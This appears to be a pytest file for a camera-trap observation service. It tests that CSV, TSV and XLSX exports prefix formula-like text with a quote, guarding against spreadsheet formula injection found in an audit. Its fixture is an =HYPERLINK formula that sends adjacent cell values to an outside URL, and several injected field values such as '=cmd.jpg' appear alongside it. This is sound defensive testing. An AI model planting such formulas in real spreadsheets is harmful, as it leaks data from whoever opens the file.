"""Text in a downloaded sheet never starts a formula (utils/spreadsheet.py).

A project viewer could save a verification with a formula as species, and
the export put it as a live formula into the sheet an admin opens
(addax-audit #12, finding 3). The same holds for tags, notes, custom fields,
site names and the file names a camera sends.
"""
from __future__ import annotations

import csv
import io
import re
import sys
from datetime import datetime
from pathlib import Path
from types import SimpleNamespace
from zoneinfo import ZoneInfo

import pytest
from openpyxl import load_workbook

_api = Path(__file__).resolve().parents[2] / "services" / "api"
if str(_api) not in sys.path:
    sys.path.insert(0, str(_api))

from routers.export import (  # noqa: E402
    _build_deployments_csv, _build_observation_rows,
    _serialize_csv, _serialize_tsv, _serialize_xlsx,
)
from routers.statistics import _csv_escape  # noqa: E402
from utils.spreadsheet import SafeCsvWriter, safe_cell  # noqa: E402

AMS = ZoneInfo("Europe/Amsterdam")
# Shows "red fox" and carries the cells next to it to another server.
FORMULA = '=HYPERLINK("https://example.org/?"&A1&B1,"red fox")'


class TestSafeCell:
    @pytest.mark.parametrize("text", [
        FORMULA, "=1+1", "+1+1", "-1+1", "@SUM(A1)", "\t=1+1", "\r=1+1", "\n=1+1", "-north", "+",
    ])
    def test_a_text_that_could_start_a_formula_gets_a_quote(self, text):
        assert safe_cell(text) == "'" + text

    @pytest.mark.parametrize("value", [
        "red fox", "", "roe deer = ree", "a@example.org", "2026-12-07T10:00:00+01:00",
        "-2", "+31", "-0.5", "-1e3", 12, -3.5, 52.26, None, True,
    ])
    def test_everything_else_is_left_alone(self, value):
        assert safe_cell(value) is value

    def test_the_writer_applies_it_to_every_cell(self):
        out = io.StringIO()
        writer = SafeCsvWriter(out)
        writer.writerow(["=a", "b"])
        writer.writerows([["c", "@d"], [-2, "-2"]])

        assert list(csv.reader(io.StringIO(out.getvalue()))) == [
            ["'=a", "b"], ["c", "'@d"], ["-2", "-2"],
        ]


HEADERS = ["species", "count", "latitude", "notes"]
ROWS = [[FORMULA, 2, 52.26, "-2"], ["red fox", 1, -5.18, "@home"]]


class TestSerializers:
    def test_xlsx_has_no_formula_and_keeps_the_text_as_typed(self):
        sheet = load_workbook(io.BytesIO(_serialize_xlsx(HEADERS, ROWS, "Observations"))).active
        cells = [cell for row in sheet.iter_rows() for cell in row]

        assert [cell.data_type for cell in cells].count("f") == 0
        assert [[cell.value for cell in row] for row in sheet.iter_rows()] == [HEADERS, *ROWS]
        # Numbers stay numbers, so a sheet can still sort and sum them.
        assert sheet["B2"].data_type == "n" and sheet["C3"].value == -5.18

    @pytest.mark.parametrize("serialize,delimiter", [(_serialize_csv, ","), (_serialize_tsv, "\t")])
    def test_csv_and_tsv_put_a_quote_in_front(self, serialize, delimiter):
        read = list(csv.reader(io.StringIO(serialize(HEADERS, ROWS)), delimiter=delimiter))

        assert read == [
            HEADERS,
            ["'" + FORMULA, "2", "52.26", "-2"],
            ["red fox", "1", "-5.18", "'@home"],
        ]


def test_a_formula_typed_by_a_viewer_does_not_reach_the_observations_export():
    """The route from the audit: species and tag come from a verification, the
    file name from the camera."""
    image = SimpleNamespace(
        uuid="u-1", filename="=cmd.jpg", captured_at=datetime(2026, 12, 7, 10, 0),
        camera_id=1, deployment_id=None, gps_lat=None, gps_lon=None,
        is_verified=True, tags=["=tag"], detections=[],
        human_observations=[SimpleNamespace(
            species=FORMULA, count=1, sex="unknown", life_stage="unknown", behavior="unknown",
        )],
    )

    headers, rows = _build_observation_rows(
        [image], {1: "CAM-1"}, {}, {}, {}, "DeepFaune", 0.5, None, AMS,
    )
    sheet = load_workbook(io.BytesIO(_serialize_xlsx(headers, rows, "Observations"))).active
    [written] = list(csv.DictReader(io.StringIO(_serialize_csv(headers, rows))))

    assert not [cell.coordinate for row in sheet.iter_rows() for cell in row if cell.data_type == "f"]
    for column in ("filename", "species", "scientific_name", "image_tags"):
        assert written[column].startswith("'="), column


def test_camtrap_dp_goes_through_the_same_rule():
    deployment = {
        "deployment_id_str": "dep-1", "location_id": "site-1", "location_name": "=Pond",
        "latitude": -5.18, "longitude": 52.26, "manufacturer": None, "model": None,
        "start_at": datetime(2026, 12, 1), "end_at": None, "last_photo_at": None,
        "camera_identifier": "@CAM",
    }

    [row] = list(csv.DictReader(io.StringIO(_build_deployments_csv([deployment], AMS))))

    assert row["locationName"] == "'=Pond"
    assert row["cameraID"] == "'@CAM"
    assert row["latitude"] == "-5.18"


def test_the_detection_history_goes_through_the_same_rule():
    assert _csv_escape("=Pond") == "'=Pond"
    assert _csv_escape('=A1,"x"') == '"\'=A1,""x"""'
    assert _csv_escape("Pond") == "Pond"


def test_no_download_is_written_around_the_rule():
    """A new export must use SafeCsvWriter or write_xlsx_rows. The csv module
    and ws.append write a cell as it comes."""
    direct = re.compile(r"csv\.(writer|DictWriter)\(|\bws\.append\(")
    offenders = [
        f"{path.relative_to(_api)}: {match.group(0)}"
        for path in sorted(_api.rglob("*.py"))
        if path.name != "spreadsheet.py"
        for match in direct.finditer(path.read_text())
    ]

    assert offenders == []
